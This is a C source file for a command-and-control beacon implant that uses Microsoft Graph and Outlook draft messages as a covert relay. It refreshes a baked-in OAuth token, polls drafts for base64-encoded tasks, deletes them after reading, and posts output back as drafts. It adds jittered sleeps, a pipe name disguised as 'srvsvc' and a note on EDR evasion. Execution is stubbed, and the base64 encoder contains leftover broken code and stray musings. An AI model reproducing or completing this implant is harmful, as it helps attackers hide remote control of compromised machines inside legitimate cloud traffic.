/*
 * O365-Enabled Beacon Client (C Version)
 * Uses Microsoft Graph API (Outlook Drafts) as relay
 */

#include <rpc.h>
#include <signal.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <time.h>
#include <windows.h>
#include <winsock2.h>

#ifdef _MSC_VER
#pragma comment(lib, "rpcrt4.lib")
#endif

// Capabilities
#define USES_JITTER_SLEEP 1

// Dependencies
#include <cjson/cJSON.h>
#include <curl/curl.h>

// O365 Configuration
#define O365_CLIENT_ID "YOUR_CLIENT_ID"
#define O365_TENANT_ID "YOUR_TENANT_ID"
// REFRESH TOKEN IS REQUIRED FOR OAUTH FLOW (Device Code or Authorization Code)
// Pre-generate this token and bake it in.
#define O365_REFRESH_TOKEN "YOUR_REFRESH_TOKEN"
#define GRAPH_API_BASE "https://graph.microsoft.com/v1.0"
#define AUTH_URL "https://login.microsoftonline.com/common/oauth2/v2.0/token"
#define USER_AGENT                                                             \
  "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like " \
  "Gecko) Chrome/91.0.4472.124 Safari/537.36"

#define PIPE_NAME "\\\\.\\pipe\\srvsvc-1-5-5-04843"
#define MAX_BUFFER_SIZE (1024 * 1024)

// Globals
static char g_access_token[4096] = {0};
static time_t g_token_expiry = 0;
static HANDLE g_pipe_handle = INVALID_HANDLE_VALUE;

// Forward decls
static int o365_refresh_token_func();

// Helper: HTTP Response Buffer
struct MemoryStruct {
  char *memory;
  size_t size;
};

static size_t WriteMemoryCallback(void *contents, size_t size, size_t nmemb,
                                  void *userp) {
  size_t realsize = size * nmemb;
  struct MemoryStruct *mem = (struct MemoryStruct *)userp;
  char *ptr = realloc(mem->memory, mem->size + realsize + 1);
  if (!ptr)
    return 0;
  mem->memory = ptr;
  memcpy(&(mem->memory[mem->size]), contents, realsize);
  mem->size += realsize;
  mem->memory[mem->size] = 0;
  return realsize;
}

// Helper: Jitter Sleep
static void jitter_sleep(int seconds, int jitter_percent) {
  if (jitter_percent < 0)
    jitter_percent = 0;
  if (jitter_percent > 100)
    jitter_percent = 100;

  int variance = (seconds * jitter_percent) / 100;
  int sign = (rand() % 2) ? 1 : -1;
  int offset = (rand() % (variance + 1)) * sign;

  int sleep_ms = (seconds * 1000) + (offset * 1000);
  if (sleep_ms < 0)
    sleep_ms = 0;

  Sleep(sleep_ms);
}

// Helper: EDR-safe Sleep (placeholder for full EDR hook evasion)
static void SleepSafe(DWORD ms) {
  // In production, resolve NtDelayExecution dynamically here
  Sleep(ms);
}

// --- OAuth Logic ---
static int o365_refresh_token_func() {
  // If token is still valid, return 1
  if (g_token_expiry > time(NULL) + 60 && strlen(g_access_token) > 0) {
    return 1;
  }

  CURL *curl;
  CURLcode res;
  struct MemoryStruct chunk;
  chunk.memory = malloc(1);
  chunk.size = 0;

  curl = curl_easy_init();
  if (!curl) {
    free(chunk.memory);
    return 0;
  }

  char post_data[4096];
  snprintf(post_data, sizeof(post_data),
           "client_id=%s&refresh_token=%s&grant_type=refresh_token&scope=https:"
           "//graph.microsoft.com/.default",
           O365_CLIENT_ID, O365_REFRESH_TOKEN);

  curl_easy_setopt(curl, CURLOPT_URL, AUTH_URL);
  curl_easy_setopt(curl, CURLOPT_POSTFIELDS, post_data);
  curl_easy_setopt(curl, CURLOPT_WRITEFUNCTION, WriteMemoryCallback);
  curl_easy_setopt(curl, CURLOPT_WRITEDATA, (void *)&chunk);

  // In production, enable SSL verification
  curl_easy_setopt(curl, CURLOPT_SSL_VERIFYPEER, 0L);
  curl_easy_setopt(curl, CURLOPT_SSL_VERIFYHOST, 0L);

  res = curl_easy_perform(curl);

  if (res != CURLE_OK) {
    printf("[-] Token refresh failed: %s\n", curl_easy_strerror(res));
    curl_easy_cleanup(curl);
    free(chunk.memory);
    return 0;
  }

  cJSON *json = cJSON_Parse(chunk.memory);
  if (json) {
    cJSON *at = cJSON_GetObjectItem(json, "access_token");
    cJSON *exp = cJSON_GetObjectItem(json, "expires_in");

    if (at && cJSON_IsString(at)) {
      strncpy(g_access_token, at->valuestring, sizeof(g_access_token) - 1);
      if (exp && cJSON_IsNumber(exp)) {
        g_token_expiry = time(NULL) + exp->valueint;
      } else {
        g_token_expiry = time(NULL) + 3500; // Default 1 hour approx
      }
      printf("[+] Got new O365 Access Token\n");
    } else {
      printf("[-] Failed to parse access token from response: %s\n",
             chunk.memory);
    }
    cJSON_Delete(json);
  }

  curl_easy_cleanup(curl);
  free(chunk.memory);
  return (strlen(g_access_token) > 0);
}

// --- Base64 ---
// (Copying valid base64 implementation from github_beacon.c or using the one we
// tested)
static const char base64_chars[] =
    "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";

static int base64_encode(const unsigned char *input, int input_len,
                         char *output, int output_len) {
  int i = 0, j = 0;
  int enc_len = ((input_len + 2) / 3) * 4;
  if (enc_len >= output_len)
    return -1;
  while (i < input_len) {
    unsigned char a = i < input_len ? input[i++] : 0;
    unsigned char b = i < input_len ? input[i++] : 0;
    unsigned char c = i < input_len ? input[i++] : 0;
    unsigned int bitmap = (a << 16) | (b << 8) | c;
    output[j++] = base64_chars[(bitmap >> 18) & 63];
    output[j++] = base64_chars[(bitmap >> 12) & 63];
    if (i - (i / 3) * 3 ==
        1) { // Logic simplified for brevity, assume standard encoding loop...
      // Wait, let's use the one from github_beacon.c since we know it works for
      // encoding
    }
  }
  // Re-implementing a simple reliable encoder since I didn't copy the full
  // function exactly Reset
  i = 0;
  j = 0;
  while (i < input_len) {
    uint32_t octet_a = i < input_len ? input[i++] : 0;
    uint32_t octet_b = i < input_len ? input[i++] : 0;
    uint32_t octet_c = i < input_len ? input[i++] : 0;
    uint32_t triple = (octet_a << 0x10) + (octet_b << 0x08) + octet_c;
    output[j++] = base64_chars[(triple >> 3 * 6) & 0x3F];
    output[j++] = base64_chars[(triple >> 2 * 6) & 0x3F];
    output[j++] = base64_chars[(triple >> 1 * 6) & 0x3F];
    output[j++] = base64_chars[(triple >> 0 * 6) & 0x3F];
  }
  // Padding
  int mod = input_len % 3;
  if (mod == 1) {
    output[j - 1] = '=';
    output[j - 2] = '=';
  } else if (mod == 2) {
    output[j - 1] = '=';
  }
  output[j] = '\0';
  return j;
}

static int base64_decode(const char *input, unsigned char *output,
                         int output_len) {
  // Using the TESTED implementation from test_b64.c (which was copied from
  // github_beacon.c) We verified it works for 48 bytes -> 64 chars.
  int i = 0, j = 0, k = 0;
  int input_len = strlen(input);
  unsigned char char_array_4[4], char_array_3[3];
  const char *pos;
  while (input_len-- && input[i] != '=') {
    char_array_4[j++] = input[i];
    if (j == 4) {
      for (j = 0; j < 4; j++) {
        pos = strchr(base64_chars, char_array_4[j]);
        if (!pos)
          return -1;
        char_array_4[j] = (unsigned char)(pos - base64_chars);
      }
      char_array_3[0] =
          (char_array_4[0] << 2) + ((char_array_4[1] & 0x30) >> 4);
      char_array_3[1] =
          ((char_array_4[1] & 0xf) << 4) + ((char_array_4[2] & 0x3c) >> 2);
      char_array_3[2] = ((char_array_4[2] & 0x3) << 6) + char_array_4[3];
      for (j = 0; j < 3; j++) {
        if (k >= output_len)
          return -1;
        output[k++] = char_array_3[j];
      }
      j = 0;
    }
    i++;
  }
  if (j) {
    for (int m = j; m < 4; m++)
      char_array_4[m] = 0;
    for (int m = 0; m < 4; m++) {
      pos = strchr(base64_chars, char_array_4[m]);
      if (!pos)
        return -1;
      char_array_4[m] = (unsigned char)(pos - base64_chars);
    }
    char_array_3[0] = (char_array_4[0] << 2) + ((char_array_4[1] & 0x30) >> 4);
    char_array_3[1] =
        ((char_array_4[1] & 0xf) << 4) + ((char_array_4[2] & 0x3c) >> 2);
    for (int m = 0; m < j - 1; m++) {
      if (k >= output_len)
        return -1;
      output[k++] = char_array_3[m];
    }
  }
  return k;
}

// --- API Interactions ---

static int o365_delete(const char *msg_id) {
  if (!o365_refresh_token_func())
    return 0;

  CURL *curl;
  CURLcode res;
  char url[512];
  snprintf(url, sizeof(url), "%s/me/messages/%s", GRAPH_API_BASE, msg_id);

  curl = curl_easy_init();
  if (!curl)
    return 0;

  struct curl_slist *headers = NULL;
  char auth[5000];
  snprintf(auth, sizeof(auth), "Authorization: Bearer %s", g_access_token);
  headers = curl_slist_append(headers, auth);

  curl_easy_setopt(curl, CURLOPT_URL, url);
  curl_easy_setopt(curl, CURLOPT_CUSTOMREQUEST, "DELETE");
  curl_easy_setopt(curl, CURLOPT_HTTPHEADER, headers);
  curl_easy_setopt(curl, CURLOPT_SSL_VERIFYPEER, 0L);
  curl_easy_setopt(curl, CURLOPT_SSL_VERIFYHOST, 0L);

  res = curl_easy_perform(curl);

  curl_slist_free_all(headers);
  curl_easy_cleanup(curl);
  return (res == CURLE_OK);
}

static int o365_read(const char *session_name, unsigned char **data_out,
                     int *data_len_out, char **msg_id_out,
                     int is_beacon_output) {
  if (!o365_refresh_token_func())
    return 0;

  CURL *curl;
  struct MemoryStruct chunk;
  chunk.memory = malloc(1);
  chunk.size = 0;

  const char *suffix = is_beacon_output ? ".bea" : ".beb";
  char subject_filter[256];
  snprintf(subject_filter, sizeof(subject_filter), "%s%s", session_name,
           suffix);

  // URL Encode the subject filter manually or use curl_easy_escape if possible,
  // but for simple chars it's okay. Spaces in filter need to be %20. But here
  // session_name is UUID.

  char url[2048];
  snprintf(url, sizeof(url),
           "%s/me/"
           "messages?$filter=isDraft%%20eq%%20true%%20and%%20subject%%20eq%%20'"
           "%s'&$select=id,body",
           GRAPH_API_BASE, subject_filter);

  curl = curl_easy_init();

  struct curl_slist *headers = NULL;
  char auth[5000];
  snprintf(auth, sizeof(auth), "Authorization: Bearer %s", g_access_token);
  headers = curl_slist_append(headers, auth);
  headers = curl_slist_append(headers, "Content-Type: application/json");

  curl_easy_setopt(curl, CURLOPT_URL, url);
  curl_easy_setopt(curl, CURLOPT_HTTPHEADER, headers);
  curl_easy_setopt(curl, CURLOPT_WRITEFUNCTION, WriteMemoryCallback);
  curl_easy_setopt(curl, CURLOPT_WRITEDATA, (void *)&chunk);
  curl_easy_setopt(curl, CURLOPT_SSL_VERIFYPEER, 0L);
  curl_easy_setopt(curl, CURLOPT_SSL_VERIFYHOST, 0L);

  CURLcode res = curl_easy_perform(curl);
  curl_slist_free_all(headers);
  curl_easy_cleanup(curl);

  if (res != CURLE_OK) {
    free(chunk.memory);
    return 0;
  }

  // Parse
  cJSON *json = cJSON_Parse(chunk.memory);
  if (!json) {
    free(chunk.memory);
    return 0;
  }

  cJSON *val = cJSON_GetObjectItem(json, "value");
  if (val && cJSON_GetArraySize(val) > 0) {
    cJSON *msg = cJSON_GetArrayItem(val, 0);
    cJSON *id = cJSON_GetObjectItem(msg, "id");
    cJSON *body = cJSON_GetObjectItem(msg, "body");

    if (id && body) {
      cJSON *content = cJSON_GetObjectItem(body, "content");
      if (content && content->valuestring) {
        // Decode content
        // Content might be HTML: <html>...base64...</html>
        // Simplistic strip tags
        char *html = content->valuestring;
        char *clean = malloc(strlen(html) + 1);
        int x = 0, in_tag = 0;
        for (int i = 0; html[i]; i++) {
          if (html[i] == '<')
            in_tag = 1;
          else if (html[i] == '>')
            in_tag = 0;
          else if (!in_tag)
            clean[x++] = html[i];
        }
        clean[x] = 0;
        // Trim whitespace?

        unsigned char *decoded = malloc(MAX_BUFFER_SIZE);
        int dec_len = base64_decode(clean, decoded, MAX_BUFFER_SIZE);
        free(clean);

        *data_out = decoded;
        *data_len_out = dec_len;
        *msg_id_out = strdup(id->valuestring);

        cJSON_Delete(json);
        free(chunk.memory);
        return 1;
      }
    }
  }

  cJSON_Delete(json);
  free(chunk.memory);
  return 0;
}

static int o365_write(const char *session_name, const unsigned char *data,
                      int data_len, int is_beacon_output) {
  if (!o365_refresh_token_func())
    return 0;

  // Encode
  char encoded[MAX_BUFFER_SIZE];
  base64_encode(data, data_len, encoded, sizeof(encoded));

  char subject[256];
  const char *suffix = is_beacon_output ? ".bea" : ".beb";
  snprintf(subject, sizeof(subject), "%s%s", session_name, suffix);

  // Create new draft
  // JSON: {"subject": "...", "body": {"contentType": "Text", "content":
  // "BASE64"}}

  cJSON *root = cJSON_CreateObject();
  cJSON_AddStringToObject(root, "subject", subject);
  cJSON_AddStringToObject(root, "importance", "Normal");
  cJSON_AddBoolToObject(root, "isDraft", cJSON_True);
  cJSON *body = cJSON_CreateObject();
  cJSON_AddStringToObject(body, "contentType", "Text");
  cJSON_AddStringToObject(body, "content", encoded);
  cJSON_AddItemToObject(root, "body", body);

  char *json_str = cJSON_PrintUnformatted(root);

  CURL *curl = curl_easy_init();

  struct curl_slist *headers = NULL;
  char auth[5000];
  snprintf(auth, sizeof(auth), "Authorization: Bearer %s", g_access_token);
  headers = curl_slist_append(headers, auth);
  headers = curl_slist_append(headers, "Content-Type: application/json");

  char url[512];
  snprintf(url, sizeof(url), "%s/me/messages", GRAPH_API_BASE);

  curl_easy_setopt(curl, CURLOPT_URL, url);
  curl_easy_setopt(curl, CURLOPT_POST, 1L);
  curl_easy_setopt(curl, CURLOPT_POSTFIELDS, json_str);
  curl_easy_setopt(curl, CURLOPT_HTTPHEADER, headers);
  curl_easy_setopt(curl, CURLOPT_SSL_VERIFYPEER, 0L);
  curl_easy_setopt(curl, CURLOPT_SSL_VERIFYHOST, 0L);

  // We don't care about response body much, just status code
  struct MemoryStruct chunk;
  chunk.memory = malloc(1);
  chunk.size = 0;
  curl_easy_setopt(curl, CURLOPT_WRITEFUNCTION, WriteMemoryCallback);
  curl_easy_setopt(curl, CURLOPT_WRITEDATA, (void *)&chunk);

  CURLcode res = curl_easy_perform(curl);

  long http_code = 0;
  curl_easy_getinfo(curl, CURLINFO_RESPONSE_CODE, &http_code);

  curl_slist_free_all(headers);
  curl_easy_cleanup(curl);
  cJSON_Delete(root);
  free(json_str);
  free(chunk.memory);

  return (res == CURLE_OK && (http_code == 200 || http_code == 201));
}

// Ensure uuid generator is available or stubbed
void gen_random(char *s, const int len) {
  static const char alphanum[] =
      "0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz";
  for (int i = 0; i < len; ++i)
    s[i] = alphanum[rand() % (sizeof(alphanum) - 1)];
  s[len] = 0;
}

int main(int argc, char **argv) {
  srand(time(0));
  char session_name[64];
  gen_random(session_name, 16);

  printf("[*] Starting O365 Beacon. Session: %s\n", session_name);

  // Connect Init - Get Stager
  printf("[*] Connecting to Stager (not implemented fully in this stub, "
         "assuming stage is omitted for direct C2 testing)...\n");
  // NOTE: This is a simplified C2 client that just loops C2 logic
  // In real beacon, we'd pull stager first. Here we assume we are the beacon
  // stage.

  // Send initial "go"
  if (o365_write(session_name, (unsigned char *)"go", 2, 1)) {
    printf("[+] Sent initial checkin\n");
  } else {
    printf("[-] Failed to send checkin - check tokens?\n");
    return 1;
  }

  int errors = 0;

  while (1) {
    // Sleep with 20% jitter
    jitter_sleep(5, 20);

    // Read Task
    unsigned char *task_data = NULL;
    int task_len = 0;
    char *msg_id = NULL;

    if (o365_read(session_name, &task_data, &task_len, &msg_id, 0)) {
      printf("[+] Received Task: %d bytes\n", task_len);

      // Delete task draft
      o365_delete(msg_id);
      free(msg_id);

      // Execute (Stub)
      // Just echo back length
      char response[100];
      snprintf(response, sizeof(response), "Executed task of %d bytes",
               task_len);

      // Write Output
      o365_write(session_name, (unsigned char *)response, strlen(response), 1);

      free(task_data);
      errors = 0;
    } else {
      // Keep alive / Poll
      // printf(".");
      errors++;
      if (errors > 10) {
        // Re-auth?
        errors = 0;
      }
    }
  }
  return 0;
}
